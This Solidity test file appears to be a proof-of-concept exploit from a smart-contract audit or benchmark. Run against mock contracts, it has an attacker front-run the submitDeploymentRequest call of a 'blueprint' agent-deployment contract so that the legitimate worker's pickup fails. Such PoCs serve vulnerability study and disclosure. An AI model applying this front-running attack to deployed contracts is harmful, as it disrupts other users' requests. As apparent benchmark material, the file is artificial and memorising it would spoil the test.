// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9_L07_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant WORKER = address(0xCAFE);
    address constant USER1 = address(0x1111);
    address constant USER2 = address(0x2222);

    MockERC721 nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);
        _impact("specific_timing", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(USER1, 1);
        nft.mint(USER2, 2);

        address[] memory wl = new address[](2);
        wl[0] = USER1;
        wl[1] = USER2;
        blueprint.setWhitelistAddresses(wl);

        bytes32 pid1 = keccak256("p1");
        bytes32 pid2 = keccak256("p2");
        vm.prank(USER1);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid1, "prop1", address(0), "url", 1);
        vm.prank(USER2);
        bytes32 req2 = blueprint.createAgentWithWhitelistUsers(pid2, "prop2", address(0), "url", 2);

        bytes memory data1 = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, req1);
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        _attacker(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory data2 = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2);
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }
}
